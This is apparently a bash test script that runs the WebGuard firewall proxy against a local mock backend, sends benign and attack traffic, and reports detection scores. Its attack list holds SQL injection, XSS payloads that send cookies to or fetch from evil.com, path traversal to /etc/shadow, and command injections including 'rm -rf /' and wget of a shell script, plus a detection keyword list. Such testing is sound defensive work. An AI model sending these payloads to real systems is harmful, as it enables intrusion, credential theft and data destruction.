#!/usr/bin/env bash
set -euo pipefail

###############################################################################
# WebGuard End-to-End Traffic Test
#
# Builds WebGuard, starts a mock backend and the proxy, sends mixed traffic
# (benign + attack), then analyses detection/access logs and scores.
#
# Dependencies: bash, curl, python3 (stdlib only)
###############################################################################

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
PROJECT_DIR="$(cd "$SCRIPT_DIR/.." && pwd)"

RESULTS_DIR="$SCRIPT_DIR/results"
STATE_DIR="$RESULTS_DIR/e2e_state"
DETECTION_LOG="$RESULTS_DIR/e2e_detections.log"
ACCESS_LOG="$RESULTS_DIR/e2e_access.log"
SCORES_CSV="$RESULTS_DIR/e2e_scores.csv"
REPORT_FILE="$RESULTS_DIR/e2e_report.txt"

PROXY_ADDR="127.0.0.1:18080"
BACKEND_ADDR="127.0.0.1:18081"

BACKEND_PID=""
WEBGUARD_PID=""

###############################################################################
# Cleanup on exit
###############################################################################
cleanup() {
    echo ""
    echo "=== Cleaning up ==="
    if [[ -n "$WEBGUARD_PID" ]] && kill -0 "$WEBGUARD_PID" 2>/dev/null; then
        echo "  Stopping WebGuard (PID $WEBGUARD_PID)..."
        kill "$WEBGUARD_PID" 2>/dev/null || true
        wait "$WEBGUARD_PID" 2>/dev/null || true
    fi
    if [[ -n "$BACKEND_PID" ]] && kill -0 "$BACKEND_PID" 2>/dev/null; then
        echo "  Stopping backend (PID $BACKEND_PID)..."
        kill "$BACKEND_PID" 2>/dev/null || true
        wait "$BACKEND_PID" 2>/dev/null || true
    fi
    echo "  Done."
}
trap cleanup EXIT

###############################################################################
# Helpers
###############################################################################
log_phase() {
    echo ""
    echo "======================================================================"
    echo "  $1"
    echo "======================================================================"
}

wait_for_port() {
    local host="$1" port="$2" label="$3" retries=30
    echo -n "  Waiting for $label on $host:$port "
    for ((i=0; i<retries; i++)); do
        if curl -s -o /dev/null --connect-timeout 1 "http://$host:$port/" 2>/dev/null; then
            echo " ready."
            return 0
        fi
        echo -n "."
        sleep 0.5
    done
    echo " FAILED (timeout after ${retries} attempts)"
    return 1
}

# Send a single request through the proxy and record the result.
# Usage: send_request <phase> <req_type> <method> <url> [extra_curl_args...]
send_request() {
    local phase="$1" req_type="$2" method="$3" url="$4"
    shift 4
    local extra_args=("$@")

    # Capture response headers into a temp variable
    local header_file
    header_file=$(mktemp)

    local status
    status=$(curl -s -o /dev/null -w "%{http_code}" \
        -X "$method" \
        -D "$header_file" \
        --max-time 5 \
        "${extra_args[@]}" \
        "http://$PROXY_ADDR$url" 2>/dev/null) || status="000"

    # Try to extract X-WebGuard-Score from response (present when blocked)
    local score="N/A"
    if [[ -f "$header_file" ]]; then
        score=$(grep -i 'X-WebGuard-Score' "$header_file" 2>/dev/null \
            | head -1 | tr -d '\r' | awk '{print $2}') || score="N/A"
        rm -f "$header_file"
    fi

    echo "$phase,$req_type,$method $url,$score,$status" >> "$SCORES_CSV"
}

###############################################################################
# Phase 0: Preparation
###############################################################################
log_phase "Phase 0: Preparation"

mkdir -p "$RESULTS_DIR"
rm -rf "$STATE_DIR"
mkdir -p "$STATE_DIR"
rm -f "$DETECTION_LOG" "$ACCESS_LOG" "$SCORES_CSV" "$REPORT_FILE"

echo "phase,request_type,url,score,status" > "$SCORES_CSV"

echo "  Results directory: $RESULTS_DIR"

###############################################################################
# Phase 1: Build WebGuard (release)
###############################################################################
log_phase "Phase 1: Building WebGuard in release mode"

cd "$PROJECT_DIR"
cargo build --release --bin webguard 2>&1 | tail -5
echo "  Build complete: $PROJECT_DIR/target/release/webguard"

###############################################################################
# Phase 2: Start Python backend
###############################################################################
log_phase "Phase 2: Starting mock HTTP backend on $BACKEND_ADDR"

python3 -c "
from http.server import HTTPServer, BaseHTTPRequestHandler
class H(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200); self.end_headers(); self.wfile.write(b'OK')
    def do_POST(self):
        self.send_response(200); self.end_headers(); self.wfile.write(b'OK')
    def do_PUT(self):
        self.send_response(200); self.end_headers(); self.wfile.write(b'OK')
    def do_DELETE(self):
        self.send_response(200); self.end_headers(); self.wfile.write(b'OK')
    def log_message(self, *a):
        pass
HTTPServer(('127.0.0.1', 18081), H).serve_forever()
" &
BACKEND_PID=$!
echo "  Backend PID: $BACKEND_PID"
wait_for_port 127.0.0.1 18081 "backend"

###############################################################################
# Phase 3: Start WebGuard proxy
###############################################################################
log_phase "Phase 3: Starting WebGuard proxy on $PROXY_ADDR -> $BACKEND_ADDR"

RUST_LOG=info "$PROJECT_DIR/target/release/webguard" \
    --mode proxy \
    --listen "$PROXY_ADDR" \
    --backend "$BACKEND_ADDR" \
    --educate \
    --data-dir "$STATE_DIR" \
    --detection-log "$DETECTION_LOG" \
    --access-log "$ACCESS_LOG" \
    --log-format json \
    --blocking \
    --no-stdout \
    > "$RESULTS_DIR/e2e_webguard_stdout.log" 2>&1 &
WEBGUARD_PID=$!
echo "  WebGuard PID: $WEBGUARD_PID"
wait_for_port 127.0.0.1 18080 "WebGuard proxy"

###############################################################################
# Traffic arrays
###############################################################################

# High-frequency benign patterns (the "normal" baseline)
BENIGN_REPEATED=(
    "GET /"
    "GET /index.html"
    "GET /api/status"
    "GET /api/health"
    "GET /favicon.ico"
    "GET /static/style.css"
    "GET /static/app.js"
    "GET /images/logo.png"
    "GET /robots.txt"
    "GET /sitemap.xml"
)

# Varied benign requests
BENIGN_VARIED=(
    "POST /login"
    "POST /api/auth/token"
    "GET /search?q=hello"
    "GET /search?q=weather+today"
    "GET /products?page=1&limit=20"
    "GET /users/profile"
    "GET /api/v2/items?sort=date"
    "POST /api/feedback"
    "GET /about"
    "GET /contact"
    "POST /newsletter/subscribe"
    "GET /docs/getting-started"
    "GET /blog/2024/01/new-features"
    "GET /api/notifications?unread=true"
    "PUT /api/settings"
    "GET /dashboard"
    "POST /api/upload"
    "GET /help/faq"
    "DELETE /api/cart/item/42"
    "GET /api/v1/metrics"
    "GET /pricing"
    "POST /api/comments"
    "GET /terms"
    "GET /privacy"
    "GET /api/categories"
    "GET /download/report.pdf"
    "POST /api/support/ticket"
    "GET /status"
    "GET /changelog"
    "GET /api/inventory?warehouse=us-east"
    "GET /search?q=running+shoes&color=blue"
    "POST /api/reviews"
    "GET /api/orders?status=pending"
    "GET /manifest.json"
    "GET /api/autocomplete?prefix=hel"
    "POST /api/checkout"
    "GET /shop/sale"
    "GET /api/recommendations"
    "GET /feed/rss"
    "GET /api/translations?lang=en"
    "POST /api/2fa/verify"
    "GET /events"
    "GET /careers"
    "POST /contact/send"
    "GET /api/friends?limit=10"
    "GET /api/timeline"
    "GET /features"
    "GET /security"
    "GET /api/export?format=csv"
    "POST /api/import"
)

# Attack payloads
ATTACKS=(
    # SQL injection variants
    "GET /products?id=1%27%20OR%20%271%27%3D%271"
    "GET /users?name=admin%27--%20"
    "GET /search?q=%27%20UNION%20SELECT%20username%2Cpassword%20FROM%20users--%20"
    "POST /login -d username=admin'%20OR%201=1--&password=x"
    "GET /api/items?sort=name%3BDROP%20TABLE%20users"
    # XSS variants
    "GET /search?q=%3Cscript%3Ealert(%27XSS%27)%3C/script%3E"
    "GET /profile?bio=%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E"
    "GET /comment?text=%3Csvg%20onload%3Dalert(document.cookie)%3E"
    "POST /api/feedback -d message=<script>document.location='http://evil.com/?c='+document.cookie</script>"
    "GET /page?title=%22%3E%3Cscript%3Efetch(%27http://evil.com%27)%3C/script%3E"
    # Path traversal
    "GET /files?name=../../../etc/passwd"
    "GET /download?file=....//....//....//etc/shadow"
    "GET /static/%2e%2e/%2e%2e/%2e%2e/etc/hosts"
    "GET /images/..%252f..%252f..%252fetc%252fpasswd"
    # Command injection
    "GET /api/ping?host=127.0.0.1%3Bcat%20/etc/passwd"
    "GET /api/dns?domain=example.com%7Cwhoami"
    "GET /health?check=%60id%60"
    "POST /api/run -d cmd=ls%20-la%20/%20%26%26%20cat%20/etc/shadow"
    "GET /api/log?file=/var/log/syslog%3Brm%20-rf%20/"
    "GET /cgi-bin/test.cgi?input=%24(wget%20http://evil.com/shell.sh)"
)

###############################################################################
# Phase 4: Send repeated benign traffic (baseline)
###############################################################################
log_phase "Phase 4: Sending 500 repeated benign requests (baseline)"

count=0
total=500
for ((i=0; i<total; i++)); do
    idx=$((i % ${#BENIGN_REPEATED[@]}))
    entry="${BENIGN_REPEATED[$idx]}"
    method="${entry%% *}"
    url="${entry#* }"
    send_request "baseline_benign" "benign_repeated" "$method" "$url"
    count=$((count + 1))
    if ((count % 100 == 0)); then
        echo "  Sent $count / $total"
    fi
done
echo "  Baseline benign complete: $count requests"

###############################################################################
# Phase 5: Send varied benign traffic
###############################################################################
log_phase "Phase 5: Sending 50 varied benign requests"

count=0
total=50
for ((i=0; i<total; i++)); do
    idx=$((i % ${#BENIGN_VARIED[@]}))
    entry="${BENIGN_VARIED[$idx]}"
    method="${entry%% *}"
    rest="${entry#* }"
    # Split URL from extra curl args (e.g. -d ...)
    url="${rest%% -*}"
    url="${url%% }"  # trim trailing space
    extra=""
    if [[ "$rest" == *" -"* ]]; then
        extra="${rest#* -}"
        extra="-$extra"
    fi
    if [[ -n "$extra" ]]; then
        send_request "varied_benign" "benign_varied" "$method" "$url" $extra
    else
        send_request "varied_benign" "benign_varied" "$method" "$url"
    fi
    count=$((count + 1))
    if ((count % 25 == 0)); then
        echo "  Sent $count / $total"
    fi
done
echo "  Varied benign complete: $count requests"

###############################################################################
# Phase 6: Send attack traffic (first wave)
###############################################################################
log_phase "Phase 6: Sending 20 attack requests (wave 1)"

count=0
for entry in "${ATTACKS[@]}"; do
    method="${entry%% *}"
    rest="${entry#* }"
    url="${rest%% -*}"
    url="${url%% }"
    extra=""
    if [[ "$rest" == *" -"* ]]; then
        extra="${rest#* -}"
        extra="-$extra"
    fi
    if [[ -n "$extra" ]]; then
        send_request "attack_wave1" "attack" "$method" "$url" $extra
    else
        send_request "attack_wave1" "attack" "$method" "$url"
    fi
    count=$((count + 1))
done
echo "  Attack wave 1 complete: $count requests"

###############################################################################
# Phase 7: More repeated benign traffic (frequency drift)
###############################################################################
log_phase "Phase 7: Sending 200 repeated benign requests (drift phase)"

count=0
total=200
for ((i=0; i<total; i++)); do
    idx=$((i % ${#BENIGN_REPEATED[@]}))
    entry="${BENIGN_REPEATED[$idx]}"
    method="${entry%% *}"
    url="${entry#* }"
    send_request "drift_benign" "benign_repeated" "$method" "$url"
    count=$((count + 1))
    if ((count % 100 == 0)); then
        echo "  Sent $count / $total"
    fi
done
echo "  Drift benign complete: $count requests"

###############################################################################
# Phase 8: Replay attack traffic (second wave)
###############################################################################
log_phase "Phase 8: Replaying 20 attack requests (wave 2)"

count=0
for entry in "${ATTACKS[@]}"; do
    method="${entry%% *}"
    rest="${entry#* }"
    url="${rest%% -*}"
    url="${url%% }"
    extra=""
    if [[ "$rest" == *" -"* ]]; then
        extra="${rest#* -}"
        extra="-$extra"
    fi
    if [[ -n "$extra" ]]; then
        send_request "attack_wave2" "attack" "$method" "$url" $extra
    else
        send_request "attack_wave2" "attack" "$method" "$url"
    fi
    count=$((count + 1))
done
echo "  Attack wave 2 complete: $count requests"

###############################################################################
# Phase 9: Brief stabilization pause
###############################################################################
log_phase "Phase 9: Waiting for learning to stabilize (3 seconds)"
sleep 3

###############################################################################
# Phase 10: Stop WebGuard and backend, parse results
###############################################################################
log_phase "Phase 10: Stopping services and generating report"

# Graceful shutdown
if kill -0 "$WEBGUARD_PID" 2>/dev/null; then
    kill "$WEBGUARD_PID" 2>/dev/null || true
    wait "$WEBGUARD_PID" 2>/dev/null || true
    echo "  WebGuard stopped."
fi
WEBGUARD_PID=""

if kill -0 "$BACKEND_PID" 2>/dev/null; then
    kill "$BACKEND_PID" 2>/dev/null || true
    wait "$BACKEND_PID" 2>/dev/null || true
    echo "  Backend stopped."
fi
BACKEND_PID=""

###############################################################################
# Phase 11: Generate findings report
###############################################################################
log_phase "Phase 11: Generating findings report"

python3 - "$SCORES_CSV" "$DETECTION_LOG" "$ACCESS_LOG" "$STATE_DIR" "$REPORT_FILE" <<'PYEOF'
import sys, os, json, csv
from collections import defaultdict

scores_csv   = sys.argv[1]
detect_log   = sys.argv[2]
access_log   = sys.argv[3]
state_dir    = sys.argv[4]
report_file  = sys.argv[5]

lines = []
def out(s=""):
    lines.append(s)
    print(s)

out("=" * 72)
out("  WebGuard End-to-End Traffic Test — Findings Report")
out("=" * 72)
out()

# ── 1. Parse scores CSV ──────────────────────────────────────────────────
rows = []
with open(scores_csv, newline="") as f:
    reader = csv.DictReader(f)
    for r in reader:
        rows.append(r)

total_requests = len(rows)

# Count by status
status_counts = defaultdict(int)
for r in rows:
    status_counts[r["status"]] += 1

# Count by phase / request_type
phase_counts = defaultdict(int)
type_counts = defaultdict(int)
for r in rows:
    phase_counts[r["phase"]] += 1
    type_counts[r["request_type"]] += 1

out(f"Total requests sent: {total_requests}")
out()
out("Requests by phase:")
for p in ["baseline_benign", "varied_benign", "attack_wave1",
          "drift_benign", "attack_wave2"]:
    out(f"  {p:25s}: {phase_counts.get(p, 0)}")
out()
out("HTTP status distribution:")
for s in sorted(status_counts):
    out(f"  {s}: {status_counts[s]}")

blocked_count = status_counts.get("403", 0)
benign_passed = sum(v for k, v in status_counts.items() if k == "200")

out()
out(f"Benign passed (200):  {benign_passed}")
out(f"Blocked (403):        {blocked_count}")
out()

# ── 2. Parse detection log (JSON lines) ─────────────────────────────────
detections = []
if os.path.exists(detect_log) and os.path.getsize(detect_log) > 0:
    with open(detect_log) as f:
        for line in f:
            line = line.strip()
            if not line:
                continue
            try:
                detections.append(json.loads(line))
            except json.JSONDecodeError:
                pass

out(f"Detection log entries: {len(detections)}")

if detections:
    severity_counts = defaultdict(int)
    for d in detections:
        severity_counts[d.get("severity", "unknown")] += 1
    out("  Severity breakdown:")
    for sev in ["critical", "high", "medium", "low", "info"]:
        if severity_counts.get(sev, 0) > 0:
            out(f"    {sev:10s}: {severity_counts[sev]}")

    blocked_in_log = sum(1 for d in detections if d.get("blocked"))
    out(f"  Blocked in detection log: {blocked_in_log}")

    det_scores = [d["threat_score"] for d in detections if "threat_score" in d]
    if det_scores:
        out(f"  Detection score range: {min(det_scores):.3f} – {max(det_scores):.3f}")
        out(f"  Detection score mean:  {sum(det_scores)/len(det_scores):.3f}")
out()

# ── 3. Parse access log for per-request scores ──────────────────────────
access_entries = []
if os.path.exists(access_log) and os.path.getsize(access_log) > 0:
    with open(access_log) as f:
        for line in f:
            line = line.strip()
            if not line:
                continue
            try:
                access_entries.append(json.loads(line))
            except json.JSONDecodeError:
                pass

out(f"Access log entries: {len(access_entries)}")

if access_entries:
    all_scores = [e["threat_score"] for e in access_entries if "threat_score" in e]
    if all_scores:
        out(f"  Overall score range: {min(all_scores):.3f} – {max(all_scores):.3f}")
        out(f"  Overall score mean:  {sum(all_scores)/len(all_scores):.3f}")

    # Separate benign vs attack URIs (heuristic: attacks have suspicious chars)
    attack_keywords = ["union", "select", "script", "alert", "onerror", "onload",
                       "passwd", "shadow", "etc/", "../", "..%", "whoami",
                       "drop%20table", ";cat", ";rm", "wget", "`id`",
                       "%60id%60", "%3b", "%7c", "%24("]
    benign_scores = []
    attack_scores = []
    for e in access_entries:
        uri_lower = e.get("uri", "").lower()
        method = e.get("method", "")
        is_attack = any(kw in uri_lower for kw in attack_keywords)
        score = e.get("threat_score", 0.0)
        if is_attack:
            attack_scores.append(score)
        else:
            benign_scores.append(score)

    out()
    out("Score distribution (from access log):")
    if benign_scores:
        out(f"  Benign  — count: {len(benign_scores):5d}  "
            f"min: {min(benign_scores):.3f}  "
            f"max: {max(benign_scores):.3f}  "
            f"mean: {sum(benign_scores)/len(benign_scores):.3f}")
    if attack_scores:
        out(f"  Attack  — count: {len(attack_scores):5d}  "
            f"min: {min(attack_scores):.3f}  "
            f"max: {max(attack_scores):.3f}  "
            f"mean: {sum(attack_scores)/len(attack_scores):.3f}")
out()

# ── 4. Frequency drift analysis ─────────────────────────────────────────
# Compare benign scores in the baseline phase vs the drift phase using the
# access log entries (ordered by time).
out("Frequency drift analysis (benign repeated traffic):")
if access_entries:
    benign_repeated_entries = [e for e in access_entries
                                if not any(kw in e.get("uri","").lower()
                                           for kw in attack_keywords)]
    if len(benign_repeated_entries) >= 100:
        first_100 = [e["threat_score"] for e in benign_repeated_entries[:100]
                     if "threat_score" in e]
        last_100  = [e["threat_score"] for e in benign_repeated_entries[-100:]
                     if "threat_score" in e]
        if first_100 and last_100:
            mean_first = sum(first_100) / len(first_100)
            mean_last  = sum(last_100) / len(last_100)
            delta = mean_last - mean_first
            direction = "DECREASED" if delta < 0 else ("INCREASED" if delta > 0 else "UNCHANGED")
            out(f"  First 100 benign mean score: {mean_first:.4f}")
            out(f"  Last  100 benign mean score: {mean_last:.4f}")
            out(f"  Delta: {delta:+.4f}  ({direction})")
            if delta < 0:
                out("  --> Frequency drift is working: repeated benign traffic scores decreased over time.")
            elif delta == 0:
                out("  --> No measurable drift (scores may already be near floor).")
            else:
                out("  --> Scores increased slightly; drift may need more traffic to manifest.")
        else:
            out("  Not enough scored entries to compare.")
    else:
        out("  Not enough benign entries for drift comparison.")
else:
    out("  (no access log data)")
out()

# ── 5. Attack wave comparison ────────────────────────────────────────────
out("Attack wave comparison (wave 1 vs wave 2):")
if access_entries:
    attack_entries = [e for e in access_entries
                      if any(kw in e.get("uri","").lower() for kw in attack_keywords)]
    half = len(attack_entries) // 2
    if half > 0:
        wave1 = [e["threat_score"] for e in attack_entries[:half] if "threat_score" in e]
        wave2 = [e["threat_score"] for e in attack_entries[half:] if "threat_score" in e]
        if wave1 and wave2:
            m1 = sum(wave1) / len(wave1)
            m2 = sum(wave2) / len(wave2)
            delta = m2 - m1
            out(f"  Wave 1 mean score: {m1:.4f}  (n={len(wave1)})")
            out(f"  Wave 2 mean score: {m2:.4f}  (n={len(wave2)})")
            out(f"  Delta: {delta:+.4f}")
            if delta > 0:
                out("  --> Detection improved: attack scores are higher on replay (system learned).")
            elif delta < 0:
                out("  --> Attack scores decreased on replay.")
            else:
                out("  --> No change between waves.")
        else:
            out("  Not enough scored attack entries.")
    else:
        out("  No attack entries found in access log (they may have been blocked).")
else:
    out("  (no access log data)")
out()

# ── 6. Persistence state ────────────────────────────────────────────────
out("Persistence state:")
state_files = []
if os.path.isdir(state_dir):
    for root, dirs, files in os.walk(state_dir):
        for fn in files:
            fp = os.path.join(root, fn)
            sz = os.path.getsize(fp)
            state_files.append((fp, sz))

if state_files:
    total_sz = sum(s for _, s in state_files)
    out(f"  Files in state directory: {len(state_files)}  (total {total_sz} bytes)")
    for fp, sz in state_files:
        out(f"    {os.path.basename(fp):40s}  {sz:>8d} bytes")
else:
    out("  No persistence state files found (persistence may not have saved yet).")
out()

# ── 7. Summary verdict ──────────────────────────────────────────────────
out("=" * 72)
out("  Summary")
out("=" * 72)
out(f"  Total requests sent through proxy : {total_requests}")
out(f"  Threats detected (detection log)  : {len(detections)}")
out(f"  Requests blocked (HTTP 403)       : {blocked_count}")
out(f"  Benign passed (HTTP 200)          : {benign_passed}")
pct_blocked = (blocked_count / total_requests * 100) if total_requests else 0
out(f"  Block rate                        : {pct_blocked:.1f}%")
out()

# Write report to file
with open(report_file, "w") as f:
    f.write("\n".join(lines))
    f.write("\n")

print()
print(f"Report saved to: {report_file}")
print(f"Scores CSV:      {scores_csv}")
print(f"Detection log:   {detect_log}")
print(f"Access log:      {access_log}")
PYEOF

log_phase "Done"
echo "  All artifacts are in: $RESULTS_DIR"
